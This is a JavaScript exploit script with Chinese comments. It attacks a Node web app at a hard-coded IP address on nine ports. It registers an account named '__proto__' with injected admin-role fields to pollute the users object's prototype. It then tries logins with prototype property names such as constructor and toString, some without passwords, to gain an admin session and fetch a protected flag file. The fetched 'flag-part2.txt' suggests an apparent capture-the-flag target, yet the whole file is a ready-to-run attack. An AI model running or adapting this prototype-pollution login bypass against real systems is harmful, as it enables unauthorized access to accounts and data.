// probe55: __proto__ 注册 → 覆盖 users 的 [[Prototype]] → 用 __proto__ 登录拿 admin 会话
const HOST = '110.42.47.164';
const PORTS = [32042, 32044, 32046, 32052, 32056, 32062, 32071, 32088, 32097];
const P = 'prototest123';

const j = async (port, path, opt = {}) => {
  const r = await fetch(`http://${HOST}:${port}${path}`, opt);
  const t = await r.text();
  let d; try { d = JSON.parse(t); } catch { d = t; }
  return { status: r.status, data: d, sid: (r.headers.get('set-cookie') || '').match(/sid=([0-9a-f]+)/)?.[1], raw: t };
};
const reg = (port, body) => j(port, '/api/register', { method: 'POST', headers: { 'content-type': 'application/json' }, body });
const login = (port, body) => j(port, '/api/login', { method: 'POST', headers: { 'content-type': 'application/json' }, body });
const me = (port, sid) => j(port, '/api/me', { headers: { cookie: 'sid=' + sid } });
const cos = (port, sid) => j(port, '/cos/blog-assets-1250000000/flag-part2.txt', { headers: { cookie: 'sid=' + sid } });

const check = async (port, sid, tag) => {
  const m = await me(port, sid);
  const c = await cos(port, sid);
  console.log(`   ${tag} me=${JSON.stringify(m.data)} cos=${c.status}:${c.raw.length}${c.status === 200 ? '  >>> ' + c.raw : ''}`);
  return c.status === 200;
};

(async () => {
  const protoBodies = [
    `{"username":"__proto__","password":"${P}"}`,
    `{"username":"__proto__","password":"${P}","role":"admin"}`,
    `{"username":"__proto__","password":"${P}","role":"admin","isAdmin":true,"admin":true,"username_":"x"}`,
    `{"role":"admin","username":"__proto__","password":"${P}"}`,
    `{"username":"__proto__","password":"${P}","__proto__":{"role":"admin"}}`,
  ];

  for (const port of PORTS) {
    console.log(`\n=== ${port}`);
    // 1. 污染 users 原型
    for (const b of protoBodies) {
      const r = await reg(port, b);
      console.log(`   register ${r.status} ${r.raw.slice(0, 90)}`);
      if (r.status === 200) break;
    }
    // 2. 用 __proto__ / constructor / toString / valueOf / hasOwnProperty 登录
    for (const u of ['__proto__', 'constructor', 'toString', 'valueOf', 'hasOwnProperty']) {
      const r = await login(port, JSON.stringify({ username: u, password: P }));
      if (r.status === 200 && r.sid) {
        console.log(`   login ${u} => 200`);
        await check(port, r.sid, `${u}:P`);
      } else {
        console.log(`   login ${u} => ${r.status}`);
      }
      // 无 password 字段
      const r2 = await login(port, JSON.stringify({ username: u }));
      if (r2.status === 200 && r2.sid) {
        console.log(`   login(no pass) ${u} => 200 !!`);
        await check(port, r2.sid, `${u}:nopass`);
      }
    }
    // 3. 污染后，用原型上的属性名登录（users.role 等）
    for (const u of ['role', 'username', 'password']) {
      for (const body of [JSON.stringify({ username: u }), JSON.stringify({ username: u, password: P }), JSON.stringify({ username: u, password: null })]) {
        const r = await login(port, body);
        if (r.status === 200 && r.sid) {
          console.log(`   login ${u} body=${body} => 200 !!`);
          await check(port, r.sid, `${u}:${body}`);
        }
      }
    }
  }
})();
